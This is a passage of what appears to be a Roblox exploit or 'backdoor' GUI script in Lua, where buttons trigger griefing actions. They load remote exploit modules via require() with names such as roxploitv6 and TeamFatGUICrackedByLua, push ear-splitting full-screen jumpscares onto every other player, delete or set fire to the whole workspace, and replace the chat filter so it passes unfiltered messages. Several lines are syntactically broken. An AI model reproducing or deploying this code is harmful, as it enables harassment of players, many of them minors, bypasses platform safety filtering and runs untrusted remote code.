		Sky.SkyboxBk = imageTwo
		Sky.SkyboxDn = imageTwo
		Sky.SkyboxFt = imageTwo
		Sky.SkyboxLf = imageTwo
		Sky.SkyboxRt = imageTwo
		Sky.SkyboxUp = imageTwo
		wait(0.15)
		Sky.SkyboxBk = imageThree
		Sky.SkyboxDn = imageThree
		Sky.SkyboxFt = imageThree
		Sky.SkyboxLf = imageThree
		Sky.SkyboxRt = imageThree
		Sky.SkyboxUp = imageThree
		wait(0.15)
		Sky.SkyboxBk = imageFour
		Sky.SkyboxDn = imageFour
		Sky.SkyboxFt = imageFour
		Sky.SkyboxLf = imageFour
		Sky.SkyboxRt = imageFour
		Sky.SkyboxUp = imageFour
		wait(0.15)
		Sky.SkyboxBk = imageFive
		Sky.SkyboxDn = imageFive
		Sky.SkyboxFt = imageFive
		Sky.SkyboxLf = imageFive
		Sky.SkyboxRt = imageFive
		Sky.SkyboxUp = imageFive
		wait(0.15)
		Sky.SkyboxBk = imageSix
		Sky.SkyboxDn = imageSix
		Sky.SkyboxFt = imageSix
		Sky.SkyboxLf = imageSix
		Sky.SkyboxRt = imageSix
		Sky.SkyboxUp = imageSix
		wait(0.15)
		Sky.SkyboxBk = imageSeven
		Sky.SkyboxDn = imageSeven
		Sky.SkyboxFt = imageSeven
		Sky.SkyboxLf = imageSeven
		Sky.SkyboxRt = imageSeven
		Sky.SkyboxUp = imageSeven
		wait(0.15)
		Sky.SkyboxBk = imageEight
		Sky.SkyboxDn = imageEight
		Sky.SkyboxFt = imageEight
		Sky.SkyboxLf = imageEight
		Sky.SkyboxRt = imageEight
		Sky.SkyboxUp = imageEight
		wait(0.15)
	end
end

script.Parent.MouseButton1Down:connect(click)

end)

local Decal25 = TextLabel5:GetChildren()[45]
local Script114 = Decal25:FindFirstChild("Script")
-- PATH: Script114
task.spawn(function()
    local script = Script114
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=11379488396" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=11379488396"
				Two.Texture = "http://www.roblox.com/asset/?id=11379488396"
				Three.Texture = "http://www.roblox.com/asset/?id=11379488396"
				Four.Texture = "http://www.roblox.com/asset/?id=11379488396"
				Five.Texture = "http://www.roblox.com/asset/?id=11379488396"
				Six.Texture = "http://www.roblox.com/asset/?id=11379488396"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local Hint23 = TextLabel5:GetChildren()[46]
local Script115 = Hint23:FindFirstChild("Script")
-- PATH: Script115
task.spawn(function()
    local script = Script115
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		if v.Name ~= me and not v.PlayerGui:FindFirstChild("Screamer") and v:FindFirstChild("PlayerGui") then
			spawn(function()
				local newgui = Instance.new("ScreenGui",v.PlayerGui)
				newgui.Name = "Screamer"
				local newimage = Instance.new("ImageLabel",newgui)
				newimage.Image = "http://www.roblox.com/asset/?id=11306962431"
				newimage.Size = UDim2.new(1,1,1,1)
				local s = Instance.new("Sound",newgui)
				s.SoundId = "rbxassetid://9069609200"
				s.Volume = 9999999999999999999999999999999999999
				s:Play()
				print("Screamed "..v.Name)
				while wait(9) do

					newimage.Parent:Remove()

				end
			end)
		end
	end
end)

end)

local re5 = TextLabel5:GetChildren()[47]
local Script116 = re5:FindFirstChild("Script")
-- PATH: Script116
task.spawn(function()
    local script = Script116
script.Parent.local function RemoteEvent_FUNC(plr)
require(9036221508).load(plr.name)
end


end)

local LocalScript28 = re5:FindFirstChild("LocalScript")
-- PATH: LocalScript28
task.spawn(function()
    local script = LocalScript28
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local re6 = TextLabel5:GetChildren()[48]
local Script117 = re6:FindFirstChild("Script")
-- PATH: Script117
task.spawn(function()
    local script = Script117
script.Parent.local function RemoteEvent_FUNC(plr)
require(12313085498).pipiu(plr.Name)
end


end)

local LocalScript29 = re6:FindFirstChild("LocalScript")
-- PATH: LocalScript29
task.spawn(function()
    local script = LocalScript29
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Kickdabells8 = TextLabel5:GetChildren()[49]
local Script118 = Kickdabells8:FindFirstChild("Script")
-- PATH: Script118
task.spawn(function()
    local script = Script118
script.Parent.MouseButton1Down:Connect(function()
	local chatservice = require(game.ServerScriptService.ChatServiceRunner.ChatService);chatservice.InternalApplyRobloxFilterNewAPI=function(self,sp,mes,textfilcon) return true,false,mes end;chatservice.InternalApplyRobloxFilter=function(self,sp,mes,toname) return mes end
end)

end)

local LocalScript30 = Kickdabells8:FindFirstChild("LocalScript")
-- PATH: LocalScript30
task.spawn(function()
    local script = LocalScript30
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Hint24 = TextLabel5:GetChildren()[50]
local Script119 = Hint24:FindFirstChild("Script")
-- PATH: Script119
task.spawn(function()
    local script = Script119
script.Parent.local function RemoteEvent_FUNC(plr)
require(12073682362).lol()
end

end)

local jump1 = Hint24:FindFirstChild("jump")
-- PATH: jump1
task.spawn(function()
    local script = jump1
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		if v.Name ~= me and not v.PlayerGui:FindFirstChild("Screamer") and v:FindFirstChild("PlayerGui") then
			spawn(function()
				local newgui = Instance.new("ScreenGui",v.PlayerGui)
				newgui.Name = "Screamer"
				local newimage = Instance.new("ImageLabel",newgui)
				newimage.Image = "http://www.roblox.com/asset/?id=12323250069"
				newimage.Size = UDim2.new(1,1,1,1)
				local s = Instance.new("Sound",newgui)
				s.SoundId = "rbxassetid://9069609200"
				s.Volume = 9999999999999999999999999999999999999
				s.Looped = true
				s:Play()
				print("Screamed "..v.Name)
				while wait(9) do

					newimage.Parent:Destroy()

				end
			end)
		end
	end
end)


end)

local LocalScript31 = Hint24:FindFirstChild("LocalScript")
-- PATH: LocalScript31
task.spawn(function()
    local script = LocalScript31
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Humus6 = TextLabel5:GetChildren()[51]
local Script120 = Humus6:FindFirstChild("Script")
-- PATH: Script120
task.spawn(function()
    local script = Script120
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=7057923071" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=7057923071"
				Two.Texture = "http://www.roblox.com/asset/?id=7057923071"
				Three.Texture = "http://www.roblox.com/asset/?id=7057923071"
				Four.Texture = "http://www.roblox.com/asset/?id=7057923071"
				Five.Texture = "http://www.roblox.com/asset/?id=7057923071"
				Six.Texture = "http://www.roblox.com/asset/?id=7057923071"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local Decal26 = TextLabel5:GetChildren()[52]
local Script121 = Decal26:FindFirstChild("Script")
-- PATH: Script121
task.spawn(function()
    local script = Script121
script.Parent.MouseButton1Click:Connect(function()
	for i,v in pairs(game.Players:GetPlayers()) do
		if v.Name ~= me and not v.PlayerGui:FindFirstChild("Screamer") and v:FindFirstChild("PlayerGui") then
			spawn(function()
				local newgui = Instance.new("ScreenGui",v.PlayerGui)
				newgui.Name = "Screamer"
				local newimage = Instance.new("ImageLabel",newgui)
				newimage.Image = "http://www.roblox.com/asset/?id=9288240216"
				newimage.Size = UDim2.new(1,1,1,1)
				local s = Instance.new("Sound",newgui)
				s.SoundId = "rbxassetid://4481852618"
				s.Volume = 9999999999999999999999999999999999999
				s.Looped = false
				s:Play()
				print("Screamed "..v.Name)
				while wait(9) do

					newimage.Parent:Destroy()

				end
			end)
		end
	end
end)

end)

local Message11 = TextLabel5:GetChildren()[53]
local Script122 = Message11:FindFirstChild("Script")
-- PATH: Script122
task.spawn(function()
    local script = Script122
function click()
	function exPro(root)
		for _, v in pairs(root:GetChildren()) do
			if v:IsA("Decal") and v.Texture ~= "http://www.roblox.com/asset/?id=9288240216" then
				v.Parent = nil
			elseif v:IsA("BasePart") then
				v.Material = "Plastic"
				v.Transparency = 0
				local One = Instance.new("Decal", v)
				local Two = Instance.new("Decal", v)
				local Three = Instance.new("Decal", v)
				local Four = Instance.new("Decal", v)
				local Five = Instance.new("Decal", v)
				local Six = Instance.new("Decal", v)
				One.Texture = "http://www.roblox.com/asset/?id=9288240216"
				Two.Texture = "http://www.roblox.com/asset/?id=9288240216"
				Three.Texture = "http://www.roblox.com/asset/?id=9288240216"
				Four.Texture = "http://www.roblox.com/asset/?id=9288240216"
				Five.Texture = "http://www.roblox.com/asset/?id=9288240216"
				Six.Texture = "http://www.roblox.com/asset/?id=9288240216"
				One.Face = "Front"
				Two.Face = "Back"
				Three.Face = "Right"
				Four.Face = "Left"
				Five.Face = "Top"
				Six.Face = "Bottom"
			end
			exPro(v)
		end
	end
	function asdf(root)
		for _, v in pairs(root:GetChildren()) do
			asdf(v)
		end
	end
	exPro(game.Workspace)
	asdf(game.Workspace)
end

script.Parent.MouseButton1Down:connect(click)

end)

local sky9 = TextLabel5:GetChildren()[54]
local Script123 = sky9:FindFirstChild("Script")
-- PATH: Script123
task.spawn(function()
    local script = Script123
function click()
	s = Instance.new("Sky")
	s.Name = "Sky"
	s.Parent = game.Lighting
	s.SkyboxBk = "http://www.roblox.com/asset/?id=12237664171"
	s.SkyboxDn = "http://www.roblox.com/asset/?id=12237664171"
	s.SkyboxFt = "http://www.roblox.com/asset/?id=12237664171"
	s.SkyboxLf = "http://www.roblox.com/asset/?id=12237664171"
	s.SkyboxRt = "http://www.roblox.com/asset/?id=12237664171"
	s.SkyboxUp = "http://www.roblox.com/asset/?id=12237664171"
	game.Lighting.TimeOfDay = 12
end

script.Parent.MouseButton1Down:connect(click)

end)

local Decal27 = TextLabel5:GetChildren()[55]
local Script124 = Decal27:FindFirstChild("Script")
-- PATH: Script124
task.spawn(function()
    local script = Script124
script.Parent.RemoteEvent.OnClientEvent:connect(function(player)
	require(11721506491)(player.Name)
end)

end)

local LocalScript32 = Decal27:FindFirstChild("LocalScript")
-- PATH: LocalScript32
task.spawn(function()
    local script = LocalScript32
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Kickdabells9 = TextLabel5:GetChildren()[56]
local Script125 = Kickdabells9:FindFirstChild("Script")
-- PATH: Script125
task.spawn(function()
    local script = Script125
function click()
	game.Workspace:ClearAllChildren()
end

script.Parent.MouseButton1Down:connect(click)

end)

local Kickdabells10 = TextLabel5:GetChildren()[57]
local Script126 = Kickdabells10:FindFirstChild("Script")
-- PATH: Script126
task.spawn(function()
    local script = Script126
script.Parent.local function RemoteEvent_FUNC(plr)
require(6422837518).roxploitv6(plr.Name)
end

end)

local LocalScript33 = Kickdabells10:FindFirstChild("LocalScript")
-- PATH: LocalScript33
task.spawn(function()
    local script = LocalScript33
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Humus7 = TextLabel5:GetChildren()[58]
local Script127 = Humus7:FindFirstChild("Script")
-- PATH: Script127
task.spawn(function()
    local script = Script127
script.Parent.MouseButton1Down:Connect(function()
	local w = workspace:GetDescendants()

	for i= 1,#w do
		if w[i]:isA("BasePart") then
			local fire = Instance.new("Fire", w[i])
		end
	end
end)

end)

local Hint25 = TextLabel5:GetChildren()[59]
local Script128 = Hint25:FindFirstChild("Script")
-- PATH: Script128
task.spawn(function()
    local script = Script128
script.Parent.local function RemoteEvent_FUNC(plr)
require(14085617275).ProblemUser(plr.name)
end

end)

local LocalScript34 = Hint25:FindFirstChild("LocalScript")
-- PATH: LocalScript34
task.spawn(function()
    local script = LocalScript34
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Decal28 = TextLabel5:GetChildren()[60]
local Script129 = Decal28:FindFirstChild("Script")
-- PATH: Script129
task.spawn(function()
    local script = Script129
script.Parent.local function RemoteEvent_FUNC(plr)
require(13772265165).TeamFatGUICrackedByLua(plr.name)
end

end)

local LocalScript35 = Decal28:FindFirstChild("LocalScript")
-- PATH: LocalScript35
task.spawn(function()
    local script = LocalScript35
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local Decal29 = TextLabel5:GetChildren()[61]
local Script130 = Decal29:FindFirstChild("Script")
-- PATH: Script130
task.spawn(function()
    local script = Script130
script.Parent.local function RemoteEvent_FUNC(plr)
require(12621812058).yeskido(plr.name)
end

end)

local LocalScript36 = Decal29:FindFirstChild("LocalScript")
-- PATH: LocalScript36
task.spawn(function()
    local script = LocalScript36
script.Parent.MouseButton1Click:Connect(function()
	script.Parent.RemoteEvent:FireClient()
end)

end)

local re7 = TextLabel5:GetChildren()[62]
local Script131 = re7:FindFirstChild("Script")
-- PATH: Script131
task.spawn(function()
    local script = Script131
function onClick()
	local tubers93		= Instance.new("Sound")
	tubers93.Parent		= game:GetService("Workspace")
	tubers93.SoundId		= "rbxassetid://6070263388"
	tubers93.Playing		= true
	tubers93.Looped		= true
	tubers93.Volume		= 9999999999999
	tubers93.Pitch      = 1

end

script.Parent.MouseButton1Down:connect(onClick)

end)

local Kickdabells11 = TextLabel5:GetChildren()[63]
local Script132 = Kickdabells11:FindFirstChild("Script")
-- PATH: Script132
task.spawn(function()
    local script = Script132
function onClick()
	local tubers93		= Instance.new("Sound")
	tubers93.Parent		= game:GetService("Workspace")
	tubers93.SoundId		= "rbxassetid://1847661783"
	tubers93.Playing		= true
	tubers93.Looped		= true
	tubers93.Pitch      = 0.8
	tubers93.Volume		= 500000000

end

script.Parent.MouseButton1Down:connect(onClick)

end)

local Message12 = TextLabel5:GetChildren()[64]
local Script133 = Message12:FindFirstChild("Script")
-- PATH: Script133
task.spawn(function()
    local script = Script133
function onClick()
	local tubers93		= Instance.new("Sound")
	tubers93.Parent		= game:GetService("Workspace")
	tubers93.SoundId		= "rbxassetid://1846575559"
	tubers93.Playing		= true
	tubers93.Looped		= true
	tubers93.Pitch      = 1.1
	tubers93.Volume		= 500000000

end

script.Parent.MouseButton1Down:connect(onClick)

end)

local Hint26 = TextLabel5:GetChildren()[65]
local Script134 = Hint26:FindFirstChild("Script")
-- PATH: Script134
task.spawn(function()
    local script = Script134
script.Parent.MouseButton1Click:Connect(function()
	for i, b in pairs(game.Workspace:GetChildren()) do
		if b:IsA("Sound") then
			m=Instance.new("DistortionSoundEffect", b)
			m.Level = 1
		end
	end
end)

end)

local Message13 = TextLabel5:GetChildren()[66]
local Script135 = Message13:FindFirstChild("Script")
-- PATH: Script135
task.spawn(function()
    local script = Script135
script.Parent.MouseButton1Down:Connect(function()
	for i, b in pairs(game.Workspace:GetChildren()) do
		if b:IsA("Sound") then
			m=Instance.new("ReverbSoundEffect", b)
		end
	end
end)

end)

local Hint27 = TextLabel5:GetChildren()[67]
local Script136 = Hint27:FindFirstChild("Script")
-- PATH: Script136
task.spawn(function()
    local script = Script136
function onClick()
	local tubers93		= Instance.new("Sound")
	tubers93.Parent		= game:GetService("Workspace")
	tubers93.SoundId		= "rbxassetid://1841647093"
	tubers93.Playing		= true
	tubers93.Looped		= true
	tubers93.Pitch      = 0.7
	tubers93.Volume		= 500000000000000000000000000

end

script.Parent.MouseButton1Down:connect(onClick)

end)

local LocalScript37 = V111:FindFirstChild("LocalScript")
-- PATH: LocalScript37
task.spawn(function()
    local script = LocalScript37
function dragify(Main)
	dragToggle = nil
	dragSpeed = 0.95 -- You can edit this.
	dragInput = nil
	dragStart = nil
	dragPos = nil

	function updateInput(input)
		Delta = input.Position - dragStart
		Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + Delta.X, startPos.Y.Scale, startPos.Y.Offset + Delta.Y)
		game:GetService("TweenService"):Create(Main, TweenInfo.new(.25), {Position = Position}):Play()
	end

	Main.InputBegan:Connect(function(input)
		if (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) then
			dragToggle = true
			dragStart = input.Position
			startPos = Main.Position
			input.Changed:Connect(function()
				if (input.UserInputState == Enum.UserInputState.End) then
					dragToggle = false
				end
			end)
		end
	end)

	Main.InputChanged:Connect(function(input)
		if (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
			dragInput = input
		end
	end)

	game:GetService("UserInputService").InputChanged:Connect(function(input)
		if (input == dragInput and dragToggle) then
			updateInput(input)
		end
	end)
end

dragify(script.Parent)

end)

